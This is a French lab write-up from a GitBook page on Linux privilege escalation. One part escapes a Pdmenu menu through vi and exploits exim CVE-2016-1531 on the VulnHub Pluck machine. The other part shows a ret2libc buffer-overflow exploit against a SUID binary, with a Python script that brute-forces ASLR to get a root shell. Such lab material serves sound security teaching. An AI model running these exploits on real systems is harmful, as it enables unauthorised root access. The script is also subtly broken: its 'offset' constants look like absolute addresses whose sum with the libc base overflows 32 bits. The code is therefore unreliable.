---
icon: folder-tree
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Personnalisé

## Premier exemple de binaire personnalisé (Pdmenu/exim) :

<details>

<summary>Téléchargez la machine <a href="https://www.vulnhub.com/entry/pluck-1,178/"><strong>pluck</strong></a></summary>



</details>

> Le premier exemple se concentre sur l'exploitation du binaire légitime exim-4.84-7, qui présente une vulnérabilité identifiée sous le nom de CVE-2016-1531. Cette vulnérabilité permet à un attaquant d'exécuter des commandes avec des privilèges en abusant de certaines variables d'environnement.

* Dans ce cas, lorsque nous accédons à l'utilisateur Paul, un **Pdmenu** lui est attribué avec certaines fonctionnalités (liste de répertoires, édition de fichiers, lancement de ping, etc.) :

<figure><img src="../../../.gitbook/assets/Pasted image 20231209172544.png" alt=""><figcaption></figcaption></figure>

* Pour échapper à ce menu, nous **éditons un fichier**, par exemple (etc/host) :

<figure><img src="../../../.gitbook/assets/Pasted image 20231209172946.png" alt=""><figcaption></figcaption></figure>

* Dans ce cas, **vi** est utilisé comme éditeur de texte :

<figure><img src="../../../.gitbook/assets/Pasted image 20231209173200.png" alt=""><figcaption></figcaption></figure>

* En consultant **gtfobins**, si nous filtrons par vi, nous obtenons les commandes pour sortir de Pdmenu et **exécuter un shell** :

<figure><img src="../../../.gitbook/assets/Pasted image 20231209173133.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/Pasted image 20231209173418.png" alt=""><figcaption></figcaption></figure>

* Nous filtrons les fichiers **SUID** et en trouvons un appelé exim :

<figure><img src="../../../.gitbook/assets/Pasted image 20231209174441.png" alt=""><figcaption></figcaption></figure>

* Avec l'outil **searchsploit**, nous recherchons d'éventuelles vulnérabilités pour ce binaire :

<figure><img src="../../../.gitbook/assets/Pasted image 20231209174714.png" alt=""><figcaption></figcaption></figure>

* Nous **téléchargeons le script** et le mettons en écoute avec **python3** pour qu'il soit téléchargé depuis la machine compromise :

<figure><img src="../../../.gitbook/assets/Pasted image 20231209175228.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/Pasted image 20231209175737.png" alt=""><figcaption></figcaption></figure>

*   Nous exécutons le script et effectivement la vulnérabilité de ce binaire est exploitée, nous obtenons ainsi un **accès root** :<br>

    <figure><img src="../../../.gitbook/assets/Pasted image 20231209175803.png" alt=""><figcaption></figcaption></figure>

## Deuxième exemple (dépassement de tampon) :

<details>

<summary><strong>Téléchargez la machine</strong> <a href="https://releases.ubuntu.com/16.04/"><strong>Ubuntu</strong></a> <strong>vulnérable</strong></summary>



</details>

<details>

<summary><strong>Installez l'outil</strong> <a href="https://github.com/longld/peda"><strong>Peda</strong></a></summary>



</details>

> Le deuxième exemple concerne un **dépassement de tampon (Buffer Overflow)** dans un [binaire](https://hack4u.io/wp-content/uploads/2023/04/custom) personnalisé sur une machine Linux 32 bits avec des protections actives et l'ASLR activé. Dans ce cas, nous nous concentrerons sur l'exploitation d'un ret2libc dans un binaire qui a des permissions SUID et dont le propriétaire est root. À travers le dépassement de tampon, nous démontrerons comment injecter des commandes privilégiées et, par conséquent, élever les privilèges de l'utilisateur.

* Le **dépassement de tampon (Buffer Overflow)** consiste à écraser certains registres du système, et comme le binaire est créé par l'utilisateur et appartient au groupe root, **il s'exécutera en tant qu'utilisateur privilégié** :

<figure><img src="../../../.gitbook/assets/Pasted image 20231211001742.png" alt=""><figcaption></figcaption></figure>

* Le binaire appelé "custom" attend une **entrée de type chaîne de caractères** et lors de son exécution, rien ne se passe :

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/Pasted image 20231210210536.png" alt=""><figcaption></figcaption></figure></div>

* Mais si nous introduisons une **chaîne très longue**, il renvoie une erreur (core dumped) :

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/Pasted image 20231210210632.png" alt=""><figcaption></figcaption></figure></div>

Nous envoyons une **chaîne courte** de AAAAAAAA et aucune **erreur n'apparaît** :

* Pour analyser le binaire en profondeur, nous utiliserons l'outil **gdb-peda**.

<figure><img src="../../../.gitbook/assets/Pasted image 20231210220021.png" alt=""><figcaption></figcaption></figure>

* Mais si nous envoyons **beaucoup de caractères**, nous obtenons l'erreur suivante :

<figure><img src="../../../.gitbook/assets/Pasted image 20231210220122.png" alt=""><figcaption></figcaption></figure>

1. La première chose à faire est de **déterminer le nombre total de chaînes** nécessaires pour écraser le registre (EIP).
   * La première méthode consiste à utiliser un **motif (pattern)** qui crée une chaîne **conçue spatialement** (dans ce cas, 300 caractères) que nous exécutons dans le binaire :

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/Pasted image 20231210221314.png" alt=""><figcaption></figcaption></figure></div>

* Dans la réponse d'**EIP**, nous voyons que la **dernière chaîne visible** est "AA8A" :

<figure><img src="../../../.gitbook/assets/Pasted image 20231210221446.png" alt=""><figcaption></figcaption></figure>

* La façon **automatique** de le faire est avec la commande `pattern offset $eip` :

<figure><img src="../../../.gitbook/assets/Pasted image 20231210222404.png" alt=""><figcaption></figcaption></figure>

* Pour vérifier cela, nous utilisons **python3** en envoyant 112 caractères A plus ensuite 4B finaux :

```bash
r $(python3 -c 'print("A"*112 + "B"*4)')
```

* En effet, nous confirmons la taille grâce à **EIP** qui détecte les 4 derniers B :

<figure><img src="../../../.gitbook/assets/Pasted image 20231210222818.png" alt=""><figcaption></figcaption></figure>

2.  Une fois que nous connaissons le nombre maximal de chaînes, nous **vérifions l'ASLR** qui va déterminer s'il y a une **aléatoire dans les adresses de mémoire** ou non :

    \- Avec la commande suivante, nous filtrons les chaînes qui nous intéressent précisément pour exécuter le binaire 10 fois afin de voir s'il change à chaque fois et de voir si la **bibliothèque C est aléatoire** ou non :

Il est effectivement "aléatoire"

<figure><img src="../../../.gitbook/assets/Pasted image 20231210225447.png" alt=""><figcaption></figcaption></figure>

3. Le problème de ces binaires de **32 bits** est souvent que si nous exécutons par exemple maintenant **1000 fois** A et filtrons par une chaîne fixe, nous voyons qu'à chaque fois, **il se répétera au moins une fois** :

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/Pasted image 20231210230609.png" alt=""><figcaption></figcaption></figure></div>

4.  L'objectif maintenant est d'abord de trouver **EIP** des chaînes (**system + exit + bin\_sh**), qui seront toujours fixes et nécessaires pour exécuter un **Bash en tant que root** comme dans l'exemple suivant mais en Python :

    <br>

    <figure><img src="../../../.gitbook/assets/Pasted image 20231210232052.png" alt=""><figcaption></figcaption></figure>

* Nous créons un **point d'arrêt (breakpoint)** pour que le flux du programme s'arrête à main :

<figure><img src="../../../.gitbook/assets/Pasted image 20231210232517.png" alt=""><figcaption></figcaption></figure>

*   Nous injectons les **EIP** de (system/exit/bin\_sh) :<br>

    <figure><img src="../../../.gitbook/assets/Pasted image 20231210232655.png" alt=""><figcaption></figcaption></figure>

5.  Une fois que nous avons tous les éléments nécessaires, essayons d'exécuter le **dépassement de tampon (Buffer Overflow)**, mais comme nous avons vu qu'il y a une **aléatoire**, nous devrons utiliser la **force brute** jusqu'à ce que la **base\_libc\_addr** soit égale à la valeur souhaitée :

    \- Avec le suivant, nous verrons les **bibliothèques qui sont en cours d'exécution** (dans ce cas, **libc.so**) :

<figure><img src="../../../.gitbook/assets/Pasted image 20231210225034.png" alt=""><figcaption></figcaption></figure>

* Avec **readelf**, nous filtrons par la bibliothèque et recherchons les variables injectées avant, qui sont (**exit et system**) avec leurs codes :

<figure><img src="../../../.gitbook/assets/Pasted image 20231210234310.png" alt=""><figcaption></figcaption></figure>

* Et pour trouver la chaîne **/bin/sh**, nous faisons ce qui suit, en ajoutant un **0x00** au début :

<figure><img src="../../../.gitbook/assets/Pasted image 20231210234828.png" alt=""><figcaption></figcaption></figure>

Le script Python3 suivant va **automatiser toute la force brute** jusqu'à ce que **base\_libc\_addr** soit la même :

```python
#!/usr/bin/python3

import subprocess
from struct import pack 
import sys 

offset = 112
before_eip = b"A" * 112

# ret2libc -> system + exit + bin_sh

base_libc_addr = 0xb7595000

system_addr_off = 0xb7d86db0
exit_addr_off = 0xb7d7a9e0
bin_sh_addr_off = 0xb7ea7b2b

system_addr = pack("<L", base_libc_addr + system_addr_off)
exit_addr = pack("<L", base_libc_addr + exit_addr_off)
bin_sh_addr = pack("<L", base_libc_addr + bin_sh_addr_off)

payload = before_eip + system_addr + exit_addr + bin_sh_addr

while True:
    result = subprocess.run(["sudo", "/usr/bin/custom", payload])

    if result.returncode == 0:
        print("\n\n [+] Exiting...\n")
        sys.exit(0)
```

<figure><img src="../../../.gitbook/assets/Pasted image 20231211003326.png" alt=""><figcaption></figcaption></figure>
